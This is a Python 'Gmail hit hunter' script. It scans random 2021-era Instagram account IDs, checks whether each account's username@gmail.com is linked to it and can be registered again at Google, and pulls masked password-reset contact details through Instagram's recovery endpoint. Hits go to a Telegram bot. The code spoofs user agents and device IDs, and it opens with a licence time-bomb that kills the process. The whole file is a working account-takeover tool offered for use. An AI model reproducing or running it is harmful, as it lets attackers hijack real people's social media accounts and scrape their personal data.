import ctypes
import sys
import os
import platform
import traceback
import requests
from email.utils import parsedate_to_datetime
from datetime import datetime, timedelta, timezone

IST = timezone(timedelta(hours=5, minutes=30))

def get_real_time_ist(timeout=3.0, retries=3):
    'Fetch real current time from trusted servers (with retries & fallback).'
    hosts = ['https://www.google.com', 'https://www.cloudflare.com', 'https://www.bing.com']
    for attempt in range(retries):
        for host in hosts:
            try:
                r = requests.head(host, timeout=timeout, allow_redirects=True)
                date_hdr = r.headers.get('Date')
                if not date_hdr:
                    raise ValueError('No Date header')
                utc_time = parsedate_to_datetime(date_hdr).astimezone(timezone.utc)
                real_time = utc_time.astimezone(IST)
                return real_time
            except Exception:
                pass
    return datetime.now(IST)

def parse_expiry_ist(expiry_str_inner):
    dt = datetime.strptime(expiry_str_inner, '%d-%b-%Y %I:%M %p')
    return dt.replace(tzinfo=IST)

def hard_exit(msg=None, code=1):
    '\nForcefully terminate the process at OS level so Python-level monkeypatching cannot bypass.\n'
    try:
        if msg:
            try:
                sys.stderr.write(str(msg) + '\n')
                sys.stderr.flush()
            except Exception:
                pass
        if os.name == 'nt':
            try:
                ctypes.windll.kernel32.ExitProcess(int(code))
            except Exception:
                pass
        else:
            try:
                libc = ctypes.CDLL(None)
                _exit = getattr(libc, '_exit', None)
                if _exit:
                    _exit(int(code))
                else:
                    libc.exit(int(code))
            except Exception:
                pass
        try:
            os._exit(int(code))
        except Exception:
            pass
        try:
            import signal
            os.kill(os.getpid(), signal.SIGKILL)
        except Exception:
            pass
    except Exception:
        try:
            raise SystemExit(code)
        except Exception:
            pass

def is_expired(expiry_ist_dt, time_fetcher=get_real_time_ist):
    now = time_fetcher()
    return now >= expiry_ist_dt

expiry_str = '25-Dec-2026 05:06 PM'
expiry = parse_expiry_ist(expiry_str)
try:
    if is_expired(expiry):
        hard_exit('❌ Expired — access denied.')
except Exception as e:
    tb = traceback.format_exc()
    hard_exit('⚠️ Real-time/expiry check failed: ' + str(e) + '\n' + tb)

import sys
import os
import time
import random
import json
import re
import requests
import threading
import uuid
import secrets
import base64
import httpx
import urllib.parse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
from user_agent import generate_user_agent
from cfonts import render

# ═════════════════════════════════════════════════════════════════
#  XAVIER UI COLORS
# ═════════════════════════════════════════════════════════════════
RESET   = '\033[0m'
BOLD    = '\033[1m'
XAVIER  = '\033[1;38;5;51m'
PURPLE  = '\033[1;38;5;135m'
GOLD    = '\033[1;38;5;220m'
WHITE   = '\033[1;37m'
DIM     = '\033[2;37m'
RED     = '\033[1;31m'
GREEN   = '\033[1;32m'
YELLOW  = '\033[1;33m'
CYAN    = '\033[1;38;5;51m'
PINK    = '\033[1;38;5;213m'

# ═════════════════════════════════════════════════════════════════
#  CONFIG
# ═════════════════════════════════════════════════════════════════
MIN_FOLLOWERS = 0
THREADS = 120
AGE_MIN_PK = 43464475395
AGE_MAX_PK = 50289297647

# ═════════════════════════════════════════════════════════════════
#  SAFE INPUT
# ═════════════════════════════════════════════════════════════════
def safe_input(prompt):
    try:
        return input(prompt).strip()
    except (EOFError, KeyboardInterrupt):
        return ""

# ═════════════════════════════════════════════════════════════════
#  BANNER
# ═════════════════════════════════════════════════════════════════
def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    print(XAVIER + "═" * 70 + RESET)
    try:
        print(render('XAVIER', font='block', colors=['cyan', 'white'], align='center'))
    except Exception:
        print(XAVIER + "     X A V I E R     " + RESET)
    print(XAVIER + "═" * 70 + RESET)
    print(f"{PURPLE}   ⚡ XAVIER GMAIL HUNTER ⚡   {DIM}| 2021 Age Range{RESET}")
    print(f"{GOLD}   👑 Credits : @x1vierr{RESET}")
    print(XAVIER + "═" * 70 + RESET)

def welcome_screen():
    clear()
    print(XAVIER + "═" * 70 + RESET)
    try:
        print(render('XAVIER', font='block', colors=['cyan', 'white'], align='center'))
    except Exception:
        print(XAVIER + "     X A V I E R     " + RESET)
    print(XAVIER + "═" * 70 + RESET)
    print()
    print(f"{GOLD}   ╔══════════════════════════════════════════════════════════╗{RESET}")
    print(f"{GOLD}   ║{RESET}  {GREEN}✦  W E L C O M E   T O   X A V I E R  ✦{RESET}              {GOLD}║{RESET}")
    print(f"{GOLD}   ╚══════════════════════════════════════════════════════════╝{RESET}")
    print()
    print(f"{WHITE}   🔥 {GOLD}Turbo Gmail Hit Hunter{RESET} {WHITE}- v2.0{RESET}")
    print(f"{WHITE}   📧 {GOLD}Dual Checker{RESET} {WHITE}- Bloks + Web Create{RESET}")
    print(f"{WHITE}   ⚡ {GOLD}120 Threads{RESET} {WHITE}- Ultra Fast{RESET}")
    print(f"{WHITE}   📅 {GOLD}Age Range{RESET} {WHITE}- 2021 Only{RESET}")
    print(f"{WHITE}   👥 {GOLD}Min Followers{RESET} {WHITE}- 0{RESET}")
    print()
    print(f"{GOLD}   ────────────────────────────────────────────────────────{RESET}")
    print(f"{PURPLE}   👑 Developed by @x1vierr{RESET}")
    print(f"{GOLD}   ────────────────────────────────────────────────────────{RESET}")
    print()
    safe_input(f"{XAVIER}   ➜ Press {GREEN}{BOLD}ENTER{RESET}{XAVIER} to continue...{RESET}")

# ═════════════════════════════════════════════════════════════════
#  STARTUP
# ═════════════════════════════════════════════════════════════════
welcome_screen()
banner()

chat_id = safe_input(f"  {GOLD}▸{RESET} {WHITE}Telegram Chat ID   :{RESET} ")
print("")
bot_token = safe_input(f"  {GOLD}▸{RESET} {WHITE}Telegram Bot Token :{RESET} ")
print("")

if not chat_id or not bot_token:
    print(f"{RED}❌ Chat ID / Bot Token missing!{RESET}")
    time.sleep(2)
    sys.exit(1)

banner()
print(f"{GREEN}⚡ Starting XAVIER Engine...{RESET}")
print(f"{DIM}   Threads: {THREADS} | Min Followers: {MIN_FOLLOWERS}{RESET}")
print(f"{DIM}   Age Range: 2021 (PK: {AGE_MIN_PK} - {AGE_MAX_PK}){RESET}")
print(f"{DIM}   Telegram: {chat_id[:10]}...{RESET}")
time.sleep(1.5)

# ═════════════════════════════════════════════════════════════════
#  STATS
# ═════════════════════════════════════════════════════════════════
start_time = time.time()
hits = 0
good = 0
bad = 0
_display_lock = threading.Lock()

def display():
    global hits, good, bad
    with _display_lock:
        uptime = int(time.time() - start_time)
        h, m, s = uptime // 3600, (uptime % 3600) // 60, uptime % 60
        sys.stdout.write(
            f"\r{XAVIER}[XAVIER]{RESET} "
            f"{DIM}│{RESET} {GREEN}HITS {hits:>4}{RESET} "
            f"{DIM}│{RESET} {XAVIER}GOOD {good:>4}{RESET} "
            f"{DIM}│{RESET} {RED}BAD {bad:>4}{RESET} "
            f"{DIM}│{RESET} ⏱  {h:02d}:{m:02d}:{s:02d}   "
        )
        sys.stdout.flush()

# ═════════════════════════════════════════════════════════════════
#  GOOGLE CHECKER
# ═════════════════════════════════════════════════════════════════
class GoogleChecker:
    def __init__(self):
        self.yy = 'azertyuiopmlkjhgfdsqwxcvbn'
        threading.Thread(target=self._refresh_token, daemon=True).start()

    def _generate_ua(self):
        return generate_user_agent()

    def _refresh_token(self):
        while True:
            try:
                n1 = ''.join(random.choice(self.yy) for _ in range(random.randrange(6, 9)))
                n2 = ''.join(random.choice(self.yy) for _ in range(random.randrange(3, 9)))
                host = ''.join(random.choice(self.yy) for _ in range(random.randrange(15, 30)))
                headers = {
                    "accept": "*/*",
                    "accept-language": "ar-IQ,ar;q=0.9,en-IQ;q=0.8,en;q=0.7,en-US;q=0.6",
                    "content-type": "application/x-www-form-urlencoded;charset=UTF-8",
                    "google-accounts-xsrf": "1",
                    "sec-ch-ua": '"Not)A;Brand";v="24", "Chromium";v="116"',
                    "sec-ch-ua-mobile": "?1",
                    "sec-ch-ua-platform": '"Android"',
                    "user-agent": self._generate_ua(),
                }
                res1 = requests.get(
                    'https://accounts.google.com/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB',
                    headers=headers
                )
                tok = re.search(
                    r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',
                    res1.text
                )
                if tok:
                    tl = tok.group(2)
                    cookies = {'__Host-GAPS': host}
                    headers2 = {
                        'authority': 'accounts.google.com',
                        'accept': '*/*',
                        'accept-language': 'en-US,en;q=0.9',
                        'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                        'google-accounts-xsrf': '1',
                        'origin': 'https://accounts.google.com',
                        'referer': 'https://accounts.google.com/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp',
                        'user-agent': self._generate_ua(),
                    }
                    data = {
                        'f.req': f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                        'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]',
                    }
                    response = requests.post(
                        'https://accounts.google.com/_/signup/validatepersonaldetails',
                        cookies=cookies, headers=headers2, data=data, timeout=15
                    )
                    if '",null,"' in response.text:
                        tl = response.text.split('",null,"')[1].split('"')[0]
                    host = response.cookies.get('__Host-GAPS', host)
                    with open('tl.txt', 'w') as f:
                        f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(10, 30))
                    continue
            except:
                pass
            try:
                headers = {
                    'accept': '*/*',
                    'accept-language': 'en',
                    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                    'origin': 'https://accounts.google.com',
                    'referer': 'https://accounts.google.com/',
                    'user-agent': self._generate_ua(),
                    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
                    'x-same-domain': '1',
                    'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
                    'sec-ch-ua-mobile': '?0',
                    'sec-ch-ua-platform': '"Windows"',
                }
                params = {'rpcids': 'NHJMOd', 'source-path': '/lifecycle/steps/signup/username', 'hl': 'en'}
                fake_email = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz1234567890.', k=random.randint(16, 26)))
                data = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{fake_email}%5C%22%2C0%2C0%2C1%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C17359%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D'
                response = requests.post(
                    'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
                    params=params, headers=headers, data=data, timeout=15
                )
                tl_match = re.search(r'"TL:([^"]+)"', response.text)
                if tl_match:
                    tl = tl_match.group(1)
                    host = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(15, 30)))
                    with open('tl.txt', 'w') as f:
                        f.write(tl + '//' + host + '\n')
                    time.sleep(random.uniform(10, 30))
                    continue
            except:
                pass
            time.sleep(random.uniform(5, 15))

    def check_availability(self, email):
        if '@' in email:
            email = email.split('@')[0]
        try:
            with open('tl.txt', 'r') as f:
                line = f.read().strip()
                if not line:
                    raise Exception("Empty tl")
                tl, host = line.split('//')
        except:
            time.sleep(3)
            try:
                with open('tl.txt', 'r') as f:
                    line = f.read().strip()
                    tl, host = line.split('//')
            except:
                return 'bad'
        cookies = {'__Host-GAPS': host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'google-accounts-xsrf': '1',
            'origin': 'https://accounts.google.com',
            'referer': f'https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&parent_directed=true&theme=mn&ddm=0&flowName=GlifWebSignIn&flowEntry=SignUp&TL={tl}',
            'user-agent': generate_user_agent(),
        }
        params = {'TL': tl}
        data = (
            f'continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F'
            f'&ddm=0&flowEntry=SignUp&service=mail&theme=mn'
            f'&f.req=%5B%22TL%3A{tl}%22%2C%22{email}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D'
            f'&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888'
            f'&cookiesDisabled=false'
            f'&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D'
            f'&gmscoreversion=undefined&flowName=GlifWebSignIn&'
        )
        response = requests.post(
            'https://accounts.google.com/_/signup/usernameavailability',
            params=params, cookies=cookies, headers=headers, data=data, timeout=10
        )
        if '"gf.uar",1' in response.text:
            return 'good'
        elif '"er",null,null,null,null,400' in response.text:
            time.sleep(1)
            return self.check_availability(email)
        else:
            return 'bad'
class InstagramChecker:
    def __init__(self):
        self.session = requests.Session()
        self.csrf = None
        self.lsd = None
        self.doc_id = "26672929172408668"
        self.lock = threading.Lock()

    def _ensure_tokens(self):
        with self.lock:
            if self.csrf and self.lsd:
                return True
        try:
            headers = {
                'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
                'x-ig-app-id': "936619743392459",
                'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                'origin': "https://www.instagram.com",
                'referer': "https://www.instagram.com/",
            }
            response = self.session.get('https://www.instagram.com/', headers=headers, timeout=20)
            if response.status_code == 200:
                csrf = response.cookies.get('csrftoken', '')
                match = re.search(r'"LSD",\[\],\{"token":"([^"]+)"\}', response.text)
                lsd = match.group(1) if match else None
                if csrf and lsd:
                    with self.lock:
                        self.csrf = csrf
                        self.lsd = lsd
                    return True
        except:
            pass
        return False

    def _check_bloks(self, email):
        url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        device = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        family = str(uuid.uuid4())
        android = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        waterfall = str(uuid.uuid4())
        payload = {
            'params': "{\"client_input_params\":{\"aac\":\"{\\\"aac_init_timestamp\\\":"+ str(int(time.time())) +",\\\"aacjid\\\":\\\""+ str(uuid.uuid4()) +"\\\",\\\"aaccs\\\":\\\""+ secrets.token_urlsafe(32) +"\\\"}\",\"flash_call_permissions_status\":{\"READ_PHONE_STATE\":\"PERMANENTLY_DENIED\",\"READ_CALL_LOG\":\"DENIED\",\"ANSWER_PHONE_CALLS\":\"DENIED\"},\"was_headers_prefill_available\":0,\"network_bssid\":null,\"sfdid\":\"\",\"fetched_email_token_list\":{},\"search_query\":\""+ email +"\",\"auth_secure_device_id\":\"\",\"ig_oauth_token\":[],\"cloud_trust_token\":null,\"was_headers_prefill_used\":0,\"sso_accounts_auth_data\":[],\"encrypted_msisdn\":\"\",\"device_network_info\":null,\"text_input_id\":\"akyuf0:61\",\"zero_balance_state\":null,\"android_build_type\":\"release\",\"accounts_list\":[],\"is_oauth_without_permission\":0,\"ig_android_qe_device_id\":\""+ device +"\",\"gms_incoming_call_retriever_eligibility\":\"client_not_supported\",\"search_screen_type\":\"email_or_username\",\"is_whatsapp_installed\":1,\"lois_settings\":{\"lois_token\":\"\"},\"ig_vetted_device_nonce\":null,\"headers_infra_flow_id\":\"\",\"fetched_email_list\":[]},\"server_params\":{\"event_request_id\":\""+ str(uuid.uuid4()) +"\",\"is_from_logged_out\":0,\"layered_homepage_experiment_group\":null,\"device_id\":\""+ android +"\",\"login_surface\":\"login_home\",\"waterfall_id\":\""+ waterfall +"\",\"INTERNAL__latency_qpl_instance_id\":6.3987980400102E13,\"is_platform_login\":0,\"context_data\":\"\",\"login_entry_point\":\"logged_out\",\"INTERNAL__latency_qpl_marker_id\":36707139,\"family_device_id\":\""+ family +"\",\"offline_experiment_group\":\"caa_iteration_v3_perf_ig_4\",\"access_flow_version\":\"pre_mt_behavior\",\"is_from_logged_in_switcher\":0,\"qe_device_id\":\""+ device +"\"}}",
            'bk_client_context': "{\"bloks_version\":\"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b\",\"styles_id\":\"instagram\"}",
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }
        headers = {
            'User-Agent': "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
            'accept-language': "en-IN, en-US",
            'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
            'x-ig-android-id': android,
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_IN",
            'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
            'x-ig-device-id': device,
            'x-ig-family-device-id': family,
            'x-ig-timezone-offset': str(int(datetime.now().astimezone().utcoffset().total_seconds())),
            'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
            'x-pigeon-rawclienttime': str(time.time()),
            'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
            'sec-ch-ua': '"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
        }
        try:
            resp = requests.post(url, data=payload, headers=headers, timeout=20)
            if f"{email}" in resp.text:
                return True
            else:
                return False
        except:
            return False

    def _check_web_create(self, email):
        if not self._ensure_tokens():
            return False
        url = "https://www.instagram.com/api/v1/web/accounts/web_create_ajax/attempt/"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36',
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-csrftoken': self.csrf,
            'x-ig-app-id': '936619743392459',
            'origin': 'https://www.instagram.com',
            'referer': 'https://www.instagram.com/accounts/emailsignup/'
        }
        cookies = {'csrftoken': self.csrf}
        username = 'testuser_' + str(random.randint(1000, 99999))
        data = {'email': email, 'username': username, 'first_name': 'Test', 'password': 'Test@123456'}
        try:
            r = self.session.post(url, headers=headers, cookies=cookies, data=data, timeout=10)
            if r.status_code == 200:
                json_data = r.json()
                if 'email' in json_data.get('errors', {}):
                    return True
            return False
        except:
            return False

    def check_email(self, email):
        if self._check_bloks(email):
            return True
        if self._check_web_create(email):
            return True
        return False

    def get_user_data(self, user_id):
        if not self._ensure_tokens():
            return None
        url = "https://www.instagram.com/api/graphql"
        headers = {
            'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            'x-ig-app-id': '936619743392459',
            'x-fb-lsd': self.lsd,
            'x-csrftoken': self.csrf,
            'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
            'sec-ch-ua-platform': '"Android"',
            'origin': 'https://www.instagram.com',
            'sec-fetch-site': 'same-origin'
        }
        cookies = {'rur': '"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'}
        variables = {
            "enable_integrity_filters": True,
            "id": str(user_id),
            "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": False,
        }
        payload = {
            'lsd': self.lsd,
            'fb_api_caller_class': 'RelayModern',
            'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
            'variables': json.dumps(variables),
            'server_timestamps': 'true',
            'doc_id': self.doc_id,
        }
        try:
            response = self.session.post(url, headers=headers, data=payload, cookies=cookies, timeout=20)
            if response.status_code == 200:
                data = response.json()
                user = data.get('data', {}).get('user')
                if user and user.get('username'):
                    return user
        except:
            pass
        return None

# ═════════════════════════════════════════════════════════════════
#  REPORT MANAGER — FIXED HTML ESCAPE
# ═════════════════════════════════════════════════════════════════
class ReportManager:
    def __init__(self, token, chat_id, proxy=None):
        self.token = token
        self.chat_id = chat_id
        self.proxy = proxy
        self.log_file = "telegram_errors.log"
        self._telegram_working = True
        self._error_logged = False

    def _send_telegram_with_retry(self, msg, retries=3, delay=2):
        url = f"https://api.telegram.org/bot{self.token}/sendMessage"
        payload = {"chat_id": self.chat_id, "text": msg, "parse_mode": "HTML"}
        session = requests.Session()
        if self.proxy:
            session.proxies.update(self.proxy)
        for attempt in range(retries):
            try:
                r = session.post(url, json=payload, timeout=15)
                if r.status_code == 200:
                    return True
                else:
                    if not self._error_logged:
                        with open(self.log_file, 'a') as f:
                            f.write(f"Telegram returned {r.status_code}: {r.text}\n")
                        self._error_logged = True
                    time.sleep(delay * (attempt + 1))
            except Exception as e:
                if not self._error_logged:
                    with open(self.log_file, 'a') as f:
                        f.write(f"Telegram send error: {e}\n")
                    self._error_logged = True
                time.sleep(delay * (attempt + 1))
        return False

    def send_telegram(self, msg):
        if not self._telegram_working:
            return False
        success = self._send_telegram_with_retry(msg)
        if not success:
            self._telegram_working = False
        return success

    def save_to_file(self, msg, filename='hits.txt'):
        with open(filename, 'a', encoding='utf-8') as f:
            f.write(f'{msg}\n')

    def _get_monetization_status(self, data):
        followers = data.get('follower_count', 0)
        posts = data.get('media_count', 0)
        is_private = data.get('is_private', True)
        if followers >= 50 and posts >= 0 and not is_private:
            return "✅ Eligible"
        else:
            return "❌ Not Eligible"

    @staticmethod
    def _esc(s):
        return str(s).replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

    def format_result(self, data):
        e = self._esc
        username = data.get('username', '')
        full_name = data.get('full_name', '')
        followers = data.get('follower_count') or 0
        following = data.get('following_count') or 0
        posts = data.get('media_count') or 0
        email = data.get('email', f"{username}@gmail.com")
        domain = email.split('@')[1] if '@' in email else 'gmail.com'
        bio = data.get('biography', '')[:50]
        year = "2021"
        reset_mask = self._fetch_reset_email(username)
        monetization = self._get_monetization_status(data)

        lines = [
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"  ✦ XAVIER HIT FOUND 💦 ✦",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"  👤 Name       : {full_name}",
            f"  🏷️ Username   : @{username}",
            f"  📧 Email      : {email}",
            f"  🌐 Domain     : {domain}",
            f"  👥 Followers  : {followers:,}",
            f"  🔄 Following  : {following:,}",
            f"  📸 Posts      : {posts}",
            f"  📅 Age        : {year}",
            f"  💬 Bio        : {bio if bio else '-'}",
            f"  🔒 Reset Mask : {reset_mask}",
            f"  💰 Monetization: {monetization}",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"  🔗 Profile    : https://instagram.com/{username}",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            "     🚀 Powered by @x1vierr ",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ]
        colored_lines = []
        for line in lines:
            if ':' in line and not line.startswith('━') and not line.startswith('  ✦') and not line.startswith('  🔗') and not line.startswith('     🚀'):
                label, value = line.split(':', 1)
                colored_lines.append(f"{BOLD}{CYAN}{label.strip()}{RESET}: {WHITE}{value.strip()}{RESET}")
            else:
                if line.startswith('  ✦'):
                    colored_lines.append(f"{GOLD}{line}{RESET}")
                elif line.startswith('  🔗'):
                    colored_lines.append(f"{CYAN}{line}{RESET}")
                elif line.startswith('     🚀'):
                    colored_lines.append(f"{YELLOW}{line}{RESET}")
                elif line.startswith('━'):
                    colored_lines.append(f"{DIM}{line}{RESET}")
                else:
                    colored_lines.append(f"{WHITE}{line}{RESET}")
        console_msg = '\n'.join(colored_lines)

        # ── HTML safe message (escape all values) ──
        profile_url = f"https://instagram.com/{e(username)}"
        html_lines = [
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"  ✦ <b>XAVIER HIT FOUND</b> 💦 ✦",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"  👤 <b>Name</b>       : {e(full_name)}",
            f"  🏷️ <b>Username</b>   : @{e(username)}",
            f"  📧 <b>Email</b>      : <code>{e(email)}</code>",
            f"  🌐 <b>Domain</b>     : {e(domain)}",
            f"  👥 <b>Followers</b>  : {e(followers)}",
            f"  🔄 <b>Following</b>  : {e(following)}",
            f"  📸 <b>Posts</b>      : {e(posts)}",
            f"  📅 <b>Age</b>        : {e(year)}",
            f"  💬 <b>Bio</b>        : {e(bio if bio else '-')}",
            f"  🔒 <b>Reset Mask</b> : <code>{e(reset_mask)}</code>",
            f"  💰 <b>Monetization</b>: {e(monetization)}",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            f"  🔗 <b>Profile</b>    : <a href='{profile_url}'>{profile_url}</a>",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
            "     🚀 <b>Powered by @x1vierr</b>",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ]
        telegram_msg = '\n'.join(html_lines)
        return console_msg, telegram_msg

    def _fetch_reset_email(self, username):
        try:
            headers = {
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                "x-ig-app-id": "936619743392459",
                "x-requested-with": "XMLHttpRequest",
                "origin": "https://www.instagram.com",
                "referer": "https://www.instagram.com/accounts/password/reset/",
            }
            client = httpx.Client(http2=True, headers=headers, timeout=10)
            r = client.post(
                "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                data={"email_or_username": username}
            )
            if r.status_code == 200:
                data = r.json()
                if data.get("status") == "ok":
                    sms_ent = data.get('sms_primary_masked_phone_number') or data.get('phone_number')
                    obf_email = data.get('obfuscated_email') or data.get('contact_point')
                    results = []
                    if sms_ent:
                        results.append(f"📞 {sms_ent}")
                    if obf_email:
                        results.append(f"📧 {obf_email}")
                    if results:
                        return " | ".join(results)
                    return data.get('dialog_body') or "-"
            return "-"
        except:
            return "-"

# ═════════════════════════════════════════════════════════════════
#  MAIN PROCESSING (2021 AGE RANGE)
# ═════════════════════════════════════════════════════════════════
reporter = ReportManager(bot_token, chat_id)
google = GoogleChecker()
insta = InstagramChecker()

def process_user():
    global hits, good, bad
    while True:
        try:
            user_id = random.randint(AGE_MIN_PK, AGE_MAX_PK)
            user_data = insta.get_user_data(user_id)
            if not user_data:
                time.sleep(random.uniform(0.05, 0.15))
                continue
            username = user_data.get('username')
            if not username:
                continue
            followers = user_data.get('follower_count', 0)
            if followers < MIN_FOLLOWERS:
                time.sleep(random.uniform(0.02, 0.08))
                continue
            email = f"{username}@gmail.com"
            if insta.check_email(email):
                good += 1
                display()
                if google.check_availability(email) == 'good':
                    hits += 1
                    display()
                    profile = {
                        'username': username,
                        'email': email,
                        'full_name': user_data.get('full_name', ''),
                        'follower_count': followers,
                        'following_count': user_data.get('following_count') or 0,
                        'media_count': user_data.get('media_count') or 0,
                        'is_private': user_data.get('is_private', False),
                        'biography': user_data.get('biography', ''),
                        'pk': user_data.get('pk', ''),
                    }
                    console_msg, telegram_msg = reporter.format_result(profile)
                    print('\n' + GOLD + '═' * 60 + RESET)
                    print(console_msg)
                    print(GOLD + '═' * 60 + RESET)
                    plain_msg = re.sub(r'<[^>]+>', '', telegram_msg)
                    reporter.save_to_file(plain_msg)
                    reporter.send_telegram(telegram_msg)
            else:
                bad += 1
                display()
            time.sleep(random.uniform(0.05, 0.15))
        except Exception as e:
            time.sleep(random.uniform(0.1, 0.2))
            continue

# ═════════════════════════════════════════════════════════════════
#  MAIN — FIXED (no early exit)
# ═════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    try:
        # Start worker threads as daemon
        for _ in range(THREADS):
            t = threading.Thread(target=process_user, daemon=True)
            t.start()
        
        print(f"{GREEN}✅ {THREADS} threads started!{RESET}")
        print(f"{DIM}   Press Ctrl+C to stop{RESET}")
        print()
        
        # Keep main thread alive forever
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print('\n' + YELLOW + '◄  XAVIER TRAIL  💦HITTER  —  SESSION ENDED  ►' + RESET)
        sys.exit(0)
    except Exception as e:
        print(f"\n{RED}❌ Fatal error: {e}{RESET}")
        time.sleep(5)
     
